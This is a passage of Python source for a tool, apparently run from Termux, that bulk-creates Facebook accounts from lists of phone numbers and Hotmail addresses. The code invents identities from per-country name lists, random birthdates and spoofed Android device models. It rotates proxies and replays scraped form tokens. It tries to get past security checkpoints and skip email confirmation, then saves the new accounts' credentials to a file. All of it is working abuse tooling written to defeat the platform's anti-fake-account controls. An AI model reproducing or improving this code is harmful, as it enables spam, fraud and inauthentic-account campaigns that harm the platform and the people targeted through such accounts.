            ["Coulibaly", "Traore", "Keita", "Diarra", "Sidibe", "Sissoko", "Konate", "Cisse"],
            [("Tecno CK6", "12"), ("itel A665L", "11")]),
    "222": ("Mauritania", ["Mohamed", "Sidi", "Cheikh", "Ahmed", "Baba", "Ely", "Moustapha", "Abdallahi"],
            ["Mariem", "Aminetou", "Fatimetou", "Aicha", "Mina", "Zeinebou", "Khadijetou", "Hawa"],
            ["Ould Mohamed", "Ould Ahmed", "Ould Sidi", "Mint Mohamed", "Mint Ahmed", "Mint Sidi", "Ba", "Sy"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "212": ("Morocco", ["Mohamed", "Youssef", "Amine", "Mehdi", "Ayoub", "Hamza", "Omar", "Bilal"],
            ["Salma", "Sara", "Yasmine", "Imane", "Kenza", "Aya", "Fatima", "Nour"],
            ["El Mansouri", "Bennani", "Alaoui", "Tazi", "Fassi", "Idrissi", "Benjelloun", "Chraibi"],
            [("SM-A047F", "12"), ("Redmi Note 11", "12")]),
    "258": ("Mozambique", ["Carlos", "Joao", "Paulo", "Antonio", "Domingos", "Mario", "Nelson", "Eduardo"],
            ["Maria", "Ana", "Isabel", "Teresa", "Carla", "Fatima", "Beatriz", "Esperanca"],
            ["Macamo", "Sitoe", "Tembe", "Chissano", "Machel", "Nhantumbo", "Mondlane", "Cossa"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "264": ("Namibia", ["Johannes", "Petrus", "Hendrik", "Simon", "Lukas", "David", "Daniel", "Thomas"],
            ["Martha", "Selma", "Helena", "Frieda", "Anna", "Maria", "Paulina", "Johanna"],
            ["Shikongo", "Amupadhi", "Nghifikepunye", "Kandjii", "Steenkamp", "Van Der Merwe", "Angula", "Sheetekela"],
            [("SM-A047F", "13"), ("moto g54", "13")]),
    "227": ("Niger", ["Moussa", "Issoufou", "Mahamadou", "Abdoulaye", "Boubacar", "Oumarou", "Idrissa", "Harouna"],
            ["Aichatou", "Fatima", "Zeinabou", "Mariama", "Hadiza", "Salamatu", "Ramatou", "Amina"],
            ["Moussa", "Mahamadou", "Issoufou", "Abdoulaye", "Harouna", "Maiga", "Garba", "Dan"],
            [("Tecno CK6", "12"), ("itel A665L", "11")]),
    "968": ("Oman", ["Abdullah", "Salem", "Said", "Khalid", "Mohammed", "Hamad", "Sultan", "Saeed"],
            ["Fatma", "Aisha", "Maryam", "Amna", "Salma", "Noor", "Reem", "Sara"],
            ["Al-Hinai", "Al-Harthi", "Al-Maamari", "Al-Busaidi", "Al-Rawahi", "Al-Kindi", "Al-Farsi", "Al-Balushi"],
            [("SM-S911B", "14"), ("Pixel 8", "14")]),
    "970": ("Palestine", ["Mohammad", "Ahmad", "Mahmoud", "Yousef", "Omar", "Ibrahim", "Khaled", "Tariq"],
            ["Nour", "aya", "Sara", "Lina", "Hiba", "Rana", "Malak", "Dina"],
            ["Abu", "Al-Masri", "Hammad", "Mansour", "Salem", "Khalil", "Darwish", "Qasem"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "40": ("Romania", ["Andrei", "Alexandru", "Gabriel", "Ionut", "Stefan", "Mihai", "Florin", "Cristian"],
           ["Elena", "Ioana", "Maria", "Andreea", "Ana", "Cristina", "Bianca", "Diana"],
           ["Popa", "Popescu", "Radu", "Dumitru", "Stoica", "Stan", "Gheorghe", "Rusu"],
           [("SM-A135F", "13"), ("Pixel 7a", "14")]),
    "221": ("Senegal", ["Moussa", "Mamadou", "Ibrahima", "Cheikh", "Ousmane", "Modou", "Abdoulaye", " Pape"],
            ["Fatou", "Awa", "Khady", "Aminata", "Mariama", "Ndeye", "Astou", "Coumba"],
            ["Ndiaye", "Diop", "Fall", "Gueye", "Sow", "Sy", "Cisse", "Kane"],
            [("Tecno CK6", "12"), ("SM-A047F", "12")]),
    "381": ("Serbia", ["Nikola", "Marko", "Luka", "Stefan", "Milos", "Aleksandar", "Uros", "Filip"],
            ["Milica", "Jelena", "Teodora", "Anja", "Sara", "Katarina", "Dunja", "Tijana"],
            ["Jovanovic", "Petrovic", "Nikolic", "Markovic", "Djordjevic", "Stojanovic", "Ilic", "Pavlovic"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "232": ("Sierra Leone", ["Mohamed", "Ibrahim", "Abdul", "Alhaji", "Abu", "Sorie", "Mustapha", "Brima"],
            ["Fatmata", "Mariama", "Aminata", "Hawa", "Kadiatu", "Binta", "Isata", "Zainab"],
            ["Kamara", "Sesay", "Bangura", "Koroma", "Conteh", "Mansaray", "Kargbo", "Turay"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "386": ("Slovenia", ["Luka", "Nik", "Jan", "Jakob", "Mark", "Zan", "Matic", "Tilen"],
            ["Ema", "Sara", "Nika", "Lara", "Mia", "Ana", "Hana", "Zala"],
            ["Novak", "Horvat", "Kovacic", "Krajnc", "Zupan", "Potocnik", "Vidmar", "Kolar"],
            [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "249": ("Sudan", ["Mohamed", "Ahmed", "Ali", "Abdelrahman", "Mustafa", "Omar", "Yassin", "Hassan"],
            ["Fatima", "Aisha", "Mariam", "Sara", "Hala", "Nour", "Reem", "Safa"],
            ["Mohamed", "Ahmed", "Ali", "Hassan", "Ibrahim", "Osman", "Abdalla", "Mahmoud"],
            [("Redmi 10A", "11"), ("SM-A047F", "12")]),
    "41": ("Switzerland", ["Noah", "Liam", "Leon", "Luca", "Finn", "Elias", "Ben", "Milo"],
           ["Mia", "Emma", "Elena", "Lea", "Mila", "Sofia", "Nina", "Lina"],
           ["Muller", "Meier", "Schmid", "Keller", "Weber", "Huber", "Schneider", "Meyer"],
           [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "963": ("Syria", ["Mohammad", "Ahmad", "Ali", "Mahmoud", "Omar", "Khaled", "Tariq", "Yousef"],
            ["Fatima", "Nour", "Sara", "Maryam", "Zeinab", "Heba", "Rasha", "Lina"],
            ["Al-Ahmad", "Al-Ali", "Al-Mohammad", "Al-Hassan", "Al-Hussein", "Al-Khalil", "Al-Ibrahim", "Al-Omar"],
            [("Redmi 10A", "11"), ("SM-A047F", "12")]),
    "992": ("Tajikistan", ["Rustam", "Farhod", "Behruz", "Daler", "Firuz", "Parviz", "Suhrob", "Tohir"],
            ["Madina", "Nilufar", "Farzona", "Malika", "Parvina", "Sabrina", "Safina", "Zarina"],
            ["Karimov", "Rahimov", "Saidov", "Sharipov", "Nazarov", "Mirzoev", "Boboev", "Safarov"],
            [("Redmi Note 11", "12"), ("SM-A135F", "12")]),
    "255": ("Tanzania", ["Juma", "Hassan", "Mohamed", "Baraka", "Kelvin", "Emmanuel", "Ally", "Salum"],
            ["Amina", "Neema", "Grace", "Rehema", "Fatuma", "Mariam", "Esther", "Zainab"],
            ["Mwamba", "Juma", "Hassan", "Mohamed", "Ally", "Kimaro", "Mushi", "Shayo"],
            [("Tecno CK6", "12"), ("SM-A047F", "12")]),
    "216": ("Tunisia", ["Mohamed", "Youssef", "Ahmed", "Mehdi", "Amine", "Aziz", "Firas", "Walid"],
            ["Mariem", "Yasmine", "Amira", "Ines", "Sarra", "Nour", "Aya", "Salma"],
            ["Trabelsi", "Ben Ali", "Gharbi", "Mejri", "Hammami", "Jlassi", "Mansouri", "Sassi"],
            [("SM-A047F", "12"), ("Redmi Note 11", "12")]),
    "998": ("Uzbekistan", ["Jasur", "Azizbek", "Sardor", "Bekzod", "Javohir", "Shohruh", "Doston", "Temur"],
            ["Madina", "Sevara", "Aziza", "Nilufar", "Farangiz", "Shahnoza", "Dilnoza", "Kamola"],
            ["Karimov", "Abdullaev", "Rakhimov", "Toshmatov", "Ismoilov", "Normatov", "Mirzaev", "Usmonov"],
            [("Redmi Note 11", "12"), ("SM-A135F", "12")]),
    "58": ("Venezuela", ["Jose", "Carlos", "Luis", "Jesus", "Angel", "Gabriel", "Daniel", "Diego"],
           ["Maria", "Valentina", "Camila", "Sofia", "Valeria", "Daniela", "Andrea", "Gabriela"],
           ["Gonzalez", "Rodriguez", "Gomez", "Perez", "Hernandez", "Martinez", "Garcia", "Sanchez"],
           [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "967": ("Yemen", ["Mohammed", "Ahmed", "Ali", "Abdullah", "Saleh", "Tariq", "Yasser", "Amr"],
            ["Fatima", "Aisha", "Mariam", "Noor", "Sara", "Huda", "Zainab", "Rasha"],
            ["Al-Yemeni", "Al-Awlaki", "Al-Shamiri", "Al-Hakimi", "Al-Zaidi", "Al-Hashidi", "Al-Qadhi", "Al-Mekhlafi"],
            [("Redmi 10A", "11"), ("SM-A047F", "12")]),
    "260": ("Zambia", ["Mwamba", "Mutale", "Bwalya", "Chanda", "Mulenga", "Tembo", "Phiri", "Kabwe"],
            ["Mutinta", "Chileshe", "Natasha", "Grace", "Mary", "Faith", "Thandiwe", "Charity"],
            ["Banda", "Phiri", "Mwansa", "Tembo", "Mulenga", "Zimba", "Chanda", "Mwanza"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "263": ("Zimbabwe", ["Tendai", "Tinashe", "Tatenda", "Takudzwa", "Tapiwa", " Kudakwashe", "Blessing", "Tinotenda"],
            ["Tariro", "Rumbidzai", "Tatenda", "Chiedza", "Nyasha", "Tanaka", "Rudo", "Vimbai"],
            ["Moyo", "Ndlovu", "Sibanda", "Dube", "Mpofu", "Zhou", "Ncube", "Nyoni"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
}


def geo(cc):
    if cc in COUNTRY:
        return COUNTRY[cc]
    reg = CC_REGION.get(cc)
    if reg:
        m, f, l = REGION[reg]
        return "Country +%s" % cc, m, f, l, [("Pixel 7", "12")]
    m, f, l = REGION["eu"]
    return "Country +%s" % cc, m, f, l, [("Pixel 7", "12")]


C_DEFAULTS = {"password": "", "cc": "880", "name_cc": "880", "proxy": "", "delay": 45,
              "retries": 6, "timeout": 35, "skip_probe": True, "fresh_id": True, "batch": 5}


def c_load_cfg():
    d = dict(C_DEFAULTS)
    try:
        with open(CONFIG_FILE) as f:
            d.update(json.load(f))
    except Exception:
        pass
    if not d.get("name_cc"):
        d["name_cc"] = d.get("cc") or FALLBACK_CC
    return d


def c_save_cfg(c):
    try:
        with open(CONFIG_FILE, "w") as f:
            json.dump(c, f, indent=2)
        chmod600(CONFIG_FILE)
    except Exception:
        pass


def c_banner():
    global WIDTH, CW
    WIDTH = _tw()
    CW = min(WIDTH, 44)
    clr()
    for ln, c in zip(BANNER, BGRAD):
        w(B + c + ln + R)
    w()
    w(B + MAG + "      T  O  O  L" + R + DEEP + "  |  FB Auto Creator" + R)
    rule()
    w(DEEP + "  engine: " + R + B + CYAN + "geo mreg" + R + B + DEEP + " . " + R +
      B + WHITE + "new fire" + R + B + DEEP + ("  [termux]" if IS_TERMUX else "") + R)
    rule()
    w()


def c_menu(cfg):
    c_banner()
    items = [("1", CYAN, "Create NUMBER"), ("2", GR, "Load numbers (/sdcard)"),
             ("3", MAG, "Name select (%s)" % geo(cfg.get("name_cc", cfg["cc"]))[0]),
             ("4", YLW, "Queue (%d)" % len(v_load_pending())),
             ("5", MAG, "Number cc +%s" % cfg["cc"]), ("6", WHITE, "Settings"),
             ("0", RD, "Back")]
    _edge("+", "-", "+", DEEP)
    _hrow("MAIN MENU", DEEP)
    _edge("+", "-", "+", DEEP)
    for k, col, label in items:
        line = " [%s]  %s" % (k, label)
        w(B + DEEP + " |" + R + B + col + line + R + " " * max(1, CW - len(line)) + B + DEEP + "|" + R)
    _edge("+", "-", "+", DEEP)
    w(DEEP + "  pass " + R + PALE + v_mask(cfg["password"]) + R)
    w()
    try:
        return input(MAG + "  > " + R).strip().lower()
    except EOFError:
        return "0"


def _cc_pick(title, current):
    c_banner()
    w(B + WHITE + "  " + title + R); rule()
    w(DEEP + "  Enter = keep +%s" % current + R); w()
    keys = sorted(COUNTRY, key=lambda k: COUNTRY[k][0])
    half = (len(keys) + 1) // 2
    for i in range(half):
        left = "[%2d] %s" % (i + 1, COUNTRY[keys[i]][0])
        right = ""
        if i + half < len(keys):
            j = i + half
            right = "[%2d] %s" % (j + 1, COUNTRY[keys[j]][0])
        w(B + CYAN + "  " + "%-22s" % left + R + (B + WHITE + right + R if right else ""))
    w(DEEP + "  ... or type any cc / country name" + R); w()
    raw = input(MAG + "  pick > " + R).strip()
    if not raw:
        return current
    cc = ""
    if raw.isdigit():
        cc = keys[int(raw) - 1] if (1 <= int(raw) <= len(keys) and len(raw) <= 2) else raw
    else:
        for k in keys:
            if raw.lower() in COUNTRY[k][0].lower():
                cc = k
                break
    if not cc:
        w(RD + "  not found." + R); pause(); return current
    return cc


def c_name_screen(cfg):
    cc = _cc_pick("NAME COUNTRY", cfg.get("name_cc", cfg["cc"]))
    cfg["name_cc"] = cc
    c_save_cfg(cfg)
    w(GR + "  name country -> %s (+%s)" % (geo(cc)[0], cc) + R); pause()


def c_geo_screen(cfg):
    cc = _cc_pick("NUMBER COUNTRY", cfg["cc"])
    cfg["cc"] = cc
    c_save_cfg(cfg)
    w(GR + "  number cc -> +%s (%s)" % (cc, geo(cc)[0]) + R); pause()


def c_settings(cfg):
    c_banner()
    w(B + WHITE + "  SETTINGS" + R); rule()
    w(DEEP + "  delay %s  batch %s  retries %s" % (cfg["delay"], cfg["batch"], cfg["retries"]) + R)
    pw = input(MAG + "  new password [Enter=keep] > " + R).strip()
    if len(pw) >= 6:
        cfg["password"] = pw
    dl = input(MAG + "  delay > " + R).strip()
    if dl.isdigit():
        cfg["delay"] = int(dl)
    bt = input(MAG + "  batch > " + R).strip()
    if bt.isdigit():
        cfg["batch"] = int(bt)
    c_save_cfg(cfg)
    w(GR + "  saved." + R); pause()


def c_collect(cfg, preset):
    if preset:
        return preset
    c_banner()
    w(B + CYAN + "  NUMBERS" + R); rule()
    w(DEEP + "  one per line, empty = start (+%s)   'f' = file" % cfg["cc"] + R); w()
    out = []
    while True:
        try:
            raw = input(WHITE + "  #%d : " % (len(out) + 1) + R).strip()
        except EOFError:
            break
        if not raw:
            if out:
                break
            continue
        if raw.lower() == "f":
            for n in c_load_file(cfg):
                if n not in out:
                    out.append(n)
            continue
        n = v_norm_number(raw, cfg["cc"])
        if n and n not in out:
            out.append(n); w(GR + "  + %s" % n + R)
    return out


def c_load_file(cfg):
    c_banner()
    w(B + CYAN + "  LOAD FROM FILE" + R); rule()
    p = input(DEEP + "  path : " + R).strip().strip("'\"")
    if not p or not os.path.exists(p):
        w(RD + "  not found." + R); pause(); return []
    out = []
    with open(p, errors="ignore") as f:
        for l in f:
            n = v_norm_number(l, cfg["cc"])
            if n and n not in out:
                out.append(n)
    w(GR + "  loaded %d." % len(out) + R); pause()
    return out


def c_create_account(ident, pw, cfg, proxies):
    cc = cfg.get("cc") or FALLBACK_CC
    ncc = cfg.get("name_cc") or cc
    cname, males, females, lasts, devs = geo(ncc)
    first, sex = (random.choice(females), "1") if random.random() < 0.5 else (random.choice(males), "2")
    p = {"phone": ident, "password": pw, "first": first, "last": random.choice(lasts),
         "sex": sex, "by": random.randint(1988, 2005), "bm": random.randint(1, 12),
         "bd": random.randint(1, 28)}
    name = "%s %s" % (first, p["last"])
    dev = random.choice(devs)
    dev_s = "Android %s . %s" % (dev[1], dev[0][:16])

    def finish(r):
        r.update({"name": name, "pass": pw, "phone": ident, "gender": sex,
                  "dob": (p["bd"], p["bm"], p["by"]), "dev": dev_s,
                  "country": cname, "name_geo": cname})
        return r

    fmts = v_variants(ident, cc)
    pool = list(proxies)
    random.shuffle(pool)
    trace, err = [], ""
    tries = max(2, int(cfg.get("retries", 6)))
    for i in range(tries):
        fmt = fmts[min(i // 2, len(fmts) - 1)]
        px = pool[i % len(pool)] if pool else None
        try:
            r = v_one_attempt(p, cfg, trace, fmt, px)
            if r["status"] == "OK":
                if not r.get("uid"):
                    r["uid"] = v_resolve_uid(r.get("cookies", {}), cfg)
                return finish(r)
            if r["status"] in ("USED", "LIMIT", "CONFIRM", "CHECKPOINT"):
                return finish(r)
            if r["status"] == "BADNUM":
                err = "bad fmt"
                continue
            if r["status"] == "FAIL" and i + 1 < tries:
                time.sleep(random.uniform(1.0, 2.2))
                continue
            return finish(r)
        except Exception as e:
            err = type(e).__name__
            time.sleep(random.uniform(1.0, 2.2))
    return finish({"status": "FAIL", "uid": "", "cookies": {}, "err": err or "unknown"})


def c_run(cfg, preset=None):
    if not cfg["password"]:
        c_banner(); w(RD + "  set password first [6]." + R); pause(); return
    jobs = c_collect(cfg, preset)
    if not jobs:
        return
    proxies = v_load_proxies()
    c_banner()
    w(B + GR + "  STARTED" + R); rule()
    w(DEEP + "  queue %d  cc +%s  name %s" % (len(jobs), cfg["cc"],
                                              geo(cfg.get("name_cc", cfg["cc"]))[0]) + R)
    w()
    ok = cf = fail = 0
    for i, job in enumerate(jobs, 1):
        hud(ok, cf, fail)
        w()
        sp = Spin("creating"); sp.start()
        try:
            r = c_create_account(job, cfg["password"], cfg, proxies)
        except Exception as e:
            r = {"status": "FAIL", "name": "-", "pass": cfg["password"], "phone": job,
                 "uid": "", "cookies": {}, "err": type(e).__name__, "gender": "1",
                 "dob": (1, 1, 2000), "dev": "-", "country": "-"}
        sp.stop()
        acc_view(i, r, True)
        v_mark_done(job)
        if r["status"] == "OK":
            ok += 1
        elif r["status"] in ("CONFIRM", "CHECKPOINT"):
            cf += 1; v_push_pending(r)
        else:
            fail += 1
        w()
        if i < len(jobs):
            time.sleep(int(cfg.get("delay", 45)))
    hud(ok, cf, fail)
    pause()


def tool_newfire():
    cfg = c_load_cfg()
    v_base_cookies()
    while True:
        ch = c_menu(cfg)
        if ch == "1":
            c_run(cfg)
        elif ch == "2":
            n = c_load_file(cfg)
            if n:
                c_run(cfg, n)
        elif ch == "3":
            c_name_screen(cfg)
        elif ch == "4":
            v_confirm_queue(cfg)
        elif ch == "5":
            c_geo_screen(cfg)
        elif ch == "6":
            c_settings(cfg)
        elif ch == "0":
            return


# ============================ hotmail creator ============================
H_CFG = os.path.join(BASE, "hotmail_config.json")
H_LIST = os.path.join(BASE, "hotmail.txt")
H_SUCCESS = "SUCCESS_HOTMAIL.txt"
H_DEFAULTS = {"password": "", "name_cc": "1", "proxy": "", "delay": 40, "retries": 4,
              "timeout": 35, "batch": 5, "fresh_id": True, "skip_probe": True,
              "cc": "", "name_geo": ""}
H_MAIL = re.compile(r"([A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,})")
H_USED = ("already registered", "already in use", "already been taken",
          "already been registered", "email address is already", "is already associated",
          "already have an account with", "already confirmed", "already taken", "email already")
H_CONFIRM = CONFIRM_WORDS + ("confirm your email", "check your email", "sent an email",
                             "we sent", "verify your email", "sent you an email",
                             "enter it below", "emailed you")
H_ERR_PAT = re.compile(
    r"(please enter[^.<]{0,60}|isn'?t valid[^.<]{0,45}|invalid email[^.<]{0,45}|"
    r"not a valid[^.<]{0,45}|already[^.<]{0,65}|too many[^.<]{0,55}|"
    r"try again later|couldn'?t create[^.<]{0,55}|choose a password|"
    r"must be at least[^.<]{0,35}|at least 6[^.<]{0,25})", re.I)


def h_load_cfg():
    d = dict(H_DEFAULTS)
    try:
        with open(H_CFG) as f:
            d.update(json.load(f))
    except Exception:
        pass
    if not d.get("name_cc"):
        d["name_cc"] = "1"
    return d


def h_save_cfg(c):
    try:
        with open(H_CFG, "w") as f:
            json.dump(c, f, indent=2)
        chmod600(H_CFG)
    except Exception:
        pass


def h_parse(raw):
    out, seen = [], set()
    for l in (raw or "").splitlines():
        l = l.strip()
        if not l or l.startswith("#"):
            continue
        for m in H_MAIL.finditer(l):
            mail = m.group(1).lower()
            if mail in seen:
                continue
            seen.add(mail)
            out.append(mail)
    return out


def h_build_payload(tk, p, mail):
    data = {}
    for name, (typ, val) in tk["inputs"].items():
        low = name.lower()
        if "phone" in low or "mobile" in low or low == "did_use_phone":
            continue
        if typ == "hidden" or low in ("lsd", "jazoest"):
            data[name] = val
    for name, opts in tk["selects"].items():
        n = name.lower()
        if "month" in n:
            want = str(p["bm"])
        elif "day" in n:
            want = str(p["bd"])
        elif "year" in n:
            want = str(p["by"])
        elif "sex" in n or "gender" in n:
            want = p["sex"]
        else:
            continue
        for v, t in opts:
            if v == want or t.strip().startswith(want):
                data[name] = v
                break
    data.update({"firstname": p["first"], "lastname": p["last"], "reg_email__": mail,
                 "reg_email_confirmation__": mail, "reg_passwd__": p["password"],
                 "sex": p["sex"], "birthday_month": str(p["bm"]),
                 "birthday_day": str(p["bd"]), "birthday_year": str(p["by"]),
                 "__CONFIRM__": "1", "terms": "on", "submit": "Sign Up",
                 "lsd": tk["lsd"], "jazoest": v_jazoest(tk["lsd"]), "app_version": "310",
                 "tg": "201", "cct": "0", "src": "0", "soft": "hjk",
                 "_fb_noscript": "1", "ns": "1"})
    if "www.facebook.com" in (tk.get("base") or ""):
        data["websubmit"] = "Sign Up"
    if tk["etok"]:
        data["e_token"] = tk["etok"]
    if tk["dhash"]:
        data["d_hash"] = tk["dhash"]
    if tk["cid"]:
        data["cid"] = tk["cid"]
    if tk.get("dtsg"):
        data["fb_dtsg"] = tk["dtsg"]
    for k in ("password", "did_use_phone", "reg_email__confirmation"):
        data.pop(k, None)
    return data


def h_mbasic_retry(p, cfg, trace):
    try:
        s = v_new_session(cfg)
        r = s.get("https://mbasic.facebook.com/reg/", timeout=cfg["timeout"], allow_redirects=True)
        act, inputs, selects = v_read_form(r.text)
        lsd = v_tok(r.text, "lsd") or inputs.get("lsd", ("", ""))[1]
        if not lsd:
            return None
        tk = {"inputs": inputs, "selects": selects, "lsd": lsd, "etok": "", "dhash": "",
              "cid": "", "dtsg": v_tok(r.text, "fb_dtsg"), "qs": "",
              "base": "https://mbasic.facebook.com"}
        data = h_build_payload(tk, p, p["phone"])
        url = urljoin("https://mbasic.facebook.com", act or "/reg/submit/")
        pr = s.post(url, data=data, timeout=cfg["timeout"] + 10, allow_redirects=True,
                    headers={"Referer": "https://mbasic.facebook.com/reg/",
                             "Origin": "https://mbasic.facebook.com",
                             "Content-Type": "application/x-www-form-urlencoded"})
        trace.append("h mbasic retry %s" % pr.status_code)
        if v_ck(s).get("c_user"):
            return {"uid": v_ck(s)["c_user"], "cookies": v_ck(s)}
        if is_checkpoint(pr.url, pr.text):
            cu = resolve_checkpoint(s, pr.url, pr.text, cfg, trace)
            if cu:
                return {"uid": cu, "cookies": v_ck(s)}
        uid, lc = v_login_retry(p["phone"], p["password"], cfg, v_ck(s))
        if uid:
            return {"uid": uid, "cookies": lc}
    except Exception as e:
        trace.append("h mbasic err %s" % type(e).__name__)
    return None


def h_err_text(body):
    txt = re.sub(r"<script.*?</script>|<style.*?</style>", " ", body or "", flags=re.S | re.I)
    txt = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", txt))
    hits = []
    for m in H_ERR_PAT.finditer(txt):
        s2 = m.group(1).strip()
        if s2 and s2.lower() not in [h.lower() for h in hits]:
            hits.append(s2)
        if len(hits) >= 3:
            break
    return " | ".join(hits)[:160]


def h_one_attempt(p, cfg, trace, mail, proxy):
    s = v_new_session(cfg, proxy)
    tk = v_harvest(s, trace, cfg, H_HOSTS)
    if not tk:
        raise RuntimeError("no token | " + " , ".join(trace[-3:]))
    data = h_build_payload(tk, p, mail)
    v_set_xref(s, tk["qs"])
    pr, best = None, None
    for act in tk["actions"]:
        try:
            time.sleep(random.uniform(0.6, 1.6))
            pr = s.post(act, data=data, timeout=cfg["timeout"] + 10, allow_redirects=True,
                        headers={"Referer": tk["base"] + "/reg/" + tk["qs"],
                                 "Origin": tk["base"],
                                 "Content-Type": "application/x-www-form-urlencoded"})
            trace.append("post %s -> %s" % (act.split("facebook.com")[-1][:18], pr.status_code))
            if pr.status_code < 400 and len(pr.text or "") > 800:
                best = pr
                low0 = (pr.text or "").lower()
                if v_ck(s).get("c_user") or any(x in low0 for x in H_CONFIRM):
                    break
        except Exception as e:
            trace.append("post err %s" % type(e).__name__)
    pr = best or pr
    if pr is None:
        raise RuntimeError("all submit paths failed")
    body = pr.text or ""
    low = body.lower()
    dump_page(body)
    if v_ck(s).get("c_user"):
        return {"status": "OK", "uid": v_ck(s)["c_user"], "cookies": v_ck(s), "fmt": mail,
                "confirmed": True}
    a2, f2, _ = v_read_form(body)
    is_confirm = (any(x in low for x in H_CONFIRM) or "confirmemail" in (pr.url or "").lower())
    if is_checkpoint(pr.url, body):
        trace.append("checkpoint hit")
        purl, fresh = cp_refresh(s, pr.url, cfg, body)
        cu = resolve_checkpoint(s, purl, fresh, cfg, trace)
        if cu:
            return {"status": "OK", "uid": cu, "cookies": v_ck(s), "fmt": mail, "confirmed": True}
        rt = h_mbasic_retry(p, cfg, trace)
        if rt:
            return {"status": "OK", "uid": rt["uid"], "cookies": rt["cookies"], "fmt": mail,
                    "confirmed": True}
        uid2, lc2 = v_login_retry(mail, p["password"], cfg, v_ck(s))
        if uid2:
            return {"status": "OK", "uid": uid2, "cookies": lc2 or v_ck(s), "fmt": mail,
                    "confirmed": False}
        return {"status": "CHECKPOINT", "uid": "", "cookies": v_ck(s), "action": a2,
                "fields": {k: v[1] for k, v in f2.items()}, "confirm_url": pr.url,
                "fmt": mail, "confirmed": False, "err": "checkpoint unsolved - queued"}
    if is_confirm:
        if cfg.get("skip_probe", True):
            ok, _ = v_try_skip(s, body, tk["base"], cfg)
            if ok:
                return {"status": "OK", "uid": v_ck(s).get("c_user", ""), "cookies": v_ck(s),
                        "fmt": mail, "confirmed": True}
        uid3, lc3 = v_login_uid(mail, p["password"], cfg, v_ck(s))
        if uid3:
            return {"status": "OK", "uid": uid3, "cookies": lc3 or v_ck(s), "fmt": mail,
                    "confirmed": False}
        return {"status": "CONFIRM", "uid": "", "cookies": v_ck(s), "action": a2,
                "fields": {k: v[1] for k, v in f2.items()}, "confirm_url": pr.url,
                "fmt": mail, "confirmed": False, "err": "email confirm pending - queued"}
    uid, lc = v_login_retry(mail, p["password"], cfg, v_ck(s))
    if uid:
        return {"status": "OK", "uid": uid, "cookies": lc or v_ck(s), "fmt": mail, "confirmed": True}
    rt = h_mbasic_retry(p, cfg, trace)
    if rt:
        return {"status": "OK", "uid": rt["uid"], "cookies": rt["cookies"], "fmt": mail,
                "confirmed": True}
    err_txt = h_err_text(body)
    blob = (err_txt + " " + low).lower()
    if any(u in blob for u in H_USED):
        return {"status": "USED", "uid": "", "cookies": v_ck(s),
                "err": err_txt or "email already used", "fmt": mail}
    if ("valid email" in blob or "isn't valid" in blob or "invalid email" in blob
            or "valid mobile" in blob):
        return {"status": "BADNUM", "uid": "", "cookies": v_ck(s),
                "err": err_txt or "bad email", "fmt": mail}
    if err_txt:
        return {"status": "FAIL", "uid": "", "cookies": v_ck(s), "err": err_txt, "fmt": mail}
    for phrase, st in ERR_WORDS:
        if phrase in low:
            return {"status": st, "uid": "", "cookies": v_ck(s), "err": phrase, "fmt": mail}
    snip = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", body))[:90].strip()
    return {"status": "FAIL", "uid": "", "cookies": v_ck(s),
            "err": "%s | %s" % (pr.status_code, snip or "empty"), "fmt": mail}


def h_create_account(mail, cfg, proxies):
    ncc = cfg.get("name_cc") or "1"
    cname, males, females, lasts, devs = geo(ncc)
    first, sex = (random.choice(females), "1") if random.random() < 0.5 else (random.choice(males), "2")
    p = {"phone": mail, "password": cfg["password"], "first": first, "last": random.choice(lasts),
         "sex": sex, "by": random.randint(1988, 2005), "bm": random.randint(1, 12),
         "bd": random.randint(1, 28)}
    name = "%s %s" % (first, p["last"])
    dev = random.choice(devs)
    dev_s = "Android %s . %s" % (dev[1], dev[0][:16])

    def finish(r):
        r.update({"name": name, "pass": cfg["password"], "phone": mail, "gender": sex,
                  "dob": (p["bd"], p["bm"], p["by"]), "dev": dev_s,
                  "country": cname, "name_geo": cname})
        return r

    pool = list(proxies)
    random.shuffle(pool)
    trace, err = [], ""
    tries = max(2, int(cfg.get("retries", 4)))
    for i in range(tries):
        px = pool[i % len(pool)] if pool else None
        try:
            r = h_one_attempt(p, cfg, trace, mail, px)
            if r["status"] == "OK":
                if not r.get("uid"):
                    r["uid"] = v_resolve_uid(r.get("cookies", {}), cfg)
                return finish(r)
            if r["status"] in ("USED", "LIMIT", "CONFIRM", "CHECKPOINT"):
                return finish(r)
            if r["status"] == "BADNUM":
                err = "bad email"
                break
            if r["status"] == "FAIL" and i + 1 < tries:
                err = r.get("err", "fail")
                time.sleep(random.uniform(1.0, 2.2))
                continue
            return finish(r)
        except Exception as e:
            err = "%s: %s" % (type(e).__name__, str(e)[:60])
            dlog("h try %d %s -> %s" % (i + 1, mail, err))
            time.sleep(random.uniform(1.0, 2.2))
    return finish({"status": "FAIL", "uid": "", "cookies": {}, "err": err or "unknown"})


def h_save_ok(r):
    mail = (r.get("phone") or "").strip()
    uid = (r.get("uid") or "").strip()
    if not mail or not uid:
        return False
    p = out_path(H_SUCCESS)
    try:
        if os.path.exists(p):
            with open(p, encoding="utf-8", errors="ignore") as f:
                for l in f:
                    if l.split("|", 1)[0].strip().lower() == mail.lower():
                        return True
        with open(p, "a", encoding="utf-8") as f:
            f.write("%s|%s|%s\n" % (mail, uid, r.get("pass", "")))
        chmod600(p)
        return True
    except Exception:
        return False


def h_banner():
    global WIDTH, CW
    WIDTH = _tw()
    CW = min(WIDTH, 44)
    clr()
    for ln, c in zip(BANNER, GGRAD):
        w(B + c + ln + R)
    w()
    w(B + MAG + "      T  O  O  L" + R + DEEP + "  |  FB Hotmail Creator" + R)
    rule()
    w(DEEP + "  engine: " + R + B + MAG + "mail reg" + R + B + DEEP + " . " + R +
      B + WHITE + "no otp" + R + B + DEEP + ("  [termux]" if IS_TERMUX else "") + R)
    rule()
    w()


def h_menu(cfg):
